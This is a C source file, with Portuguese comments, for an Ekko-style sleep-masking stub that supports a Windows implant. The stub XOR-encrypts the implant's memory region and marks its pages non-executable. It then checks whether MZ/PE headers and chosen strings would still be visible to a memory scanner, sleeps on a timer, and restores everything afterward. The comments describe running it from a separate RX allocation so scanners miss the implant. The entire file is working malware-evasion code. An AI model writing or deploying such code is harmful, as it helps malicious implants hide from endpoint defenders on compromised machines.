// language: C, file: ekko_helper.c, target: Windows x64, GCC 16 (-O2 -fno-pic)
// Rotina de mascara executada FORA da imagem do implante: cifra a regiao,
// torna as paginas nao-executaveis, mede o que um scanner veria (MZ, PE e
// strings), dorme no timer e restaura tudo. Tudo por ponteiros de funcao; sem
// globais, sem imports, sem relocacao: as bytes podem ser copiadas para uma
// alocacao RX e chamadas de la (thread com start address fora do modulo).
typedef unsigned long long u64;
typedef unsigned long u32;

typedef struct EkkoParams {
    unsigned char* region;
    u64 len;
    unsigned char key;
    void* (*vprotect)(void*, u64, u32, u32*);
    u32 (*wait_for)(void*, u32);
    int (*set_event)(void*);
    void* ev_masked;
    void* ev_done;
    void* timer;
    u32 ms;
    u32 protect_before;
    u32 protect_during;
    volatile u64 mz;
    volatile u64 pe;
    volatile u64 strings;
    u64 mz_after;
    u64 pe_after;
    u64 strings_after;
    const unsigned char* needles[8];
    u32 needle_lens[8];
    u32 n_needles;
} EkkoParams;

static __attribute__((always_inline)) inline u32 scan_mz(const unsigned char* p, u64 n) {
    // MZ de modulo: assinatura na posicao 0 (o que um scanner de modulo le).
    return (n >= 2 && p[0] == 0x4D && p[1] == 0x5A) ? 1u : 0u;
}

static __attribute__((always_inline)) inline u32 scan_pe(const unsigned char* p, u64 n) {
    // PE de verdade: e_lfanew em 0x3C apontando para "PE\0\0" dentro da regiao.
    if (n < 0x40) return 0;
    u32 off = 0;
    for (int i = 0; i < 4; ++i) off |= (u32)p[0x3C + i] << (8 * i);
    if ((u64)off + 4 > n) return 0;
    return (p[off] == 'P' && p[off + 1] == 'E' && p[off + 2] == 0 && p[off + 3] == 0)
               ? 1u : 0u;
}
static __attribute__((always_inline)) inline u32 scan_needle(const unsigned char* p, u64 n, const unsigned char* needle,
                       u32 len) {
    u32 total = 0;
    if (!needle || !len || len > 64) return 0;
    for (u64 i = 0; i + len <= n; ++i) {
        u32 k = 0;
        for (; k < len; ++k) {
            if (p[i + k] != needle[k]) break;
        }
        if (k == len) ++total;
    }
    return total;
}

__declspec(dllexport) __attribute__((section(".ekko"))) void ekko_stub(EkkoParams* p) {
    u64 i;
    u32 old = 0;

    // 1. cifra a regiao inteira (chave por ciclo, passada pelo chamador)
    for (i = 0; i < p->len; ++i) p->region[i] ^= p->key;

    // 2. paginas nao-executaveis: scanner de memoria nao executa nem procura
    p->vprotect(p->region, p->len, 0x02 /* PAGE_READONLY */, &old);
    p->protect_during = old;

    // 3. mede o que existe na regiao cifrada, ainda dentro do sono
    p->mz = scan_mz(p->region, p->len);
    p->pe = scan_pe(p->region, p->len);
    u64 achados = 0;
    for (u32 n = 0; n < p->n_needles && n < 8; ++n) {
        achados += scan_needle(p->region, p->len, p->needles[n], p->needle_lens[n]);
    }
    p->strings = achados;
    p->set_event(p->ev_masked);

    // 4. dorme no timer do chamador (kernel) com a regiao cifrada e RO
    if (p->timer) {
        p->wait_for(p->timer, 0xFFFFFFFFu);
    } else {
        p->wait_for((void*)0, p->ms);
    }

    // 5. segunda medida, no fim do sono
    p->mz_after = scan_mz(p->region, p->len);
    p->pe_after = scan_pe(p->region, p->len);
    achados = 0;
    for (u32 n = 0; n < p->n_needles && n < 8; ++n) {
        achados += scan_needle(p->region, p->len, p->needles[n], p->needle_lens[n]);
    }
    p->strings_after = achados;

    // 6. devolve escrita (ainda sem execucao), decifra e restaura a protecao
    u32 devolveu = 0;
    p->vprotect(p->region, p->len, 0x04 /* PAGE_READWRITE */, &devolveu);
    for (i = 0; i < p->len; ++i) p->region[i] ^= p->key;
    u32 restaurada = 0;
    p->vprotect(p->region, p->len, old, &restaurada);
    p->set_event(p->ev_done);
}
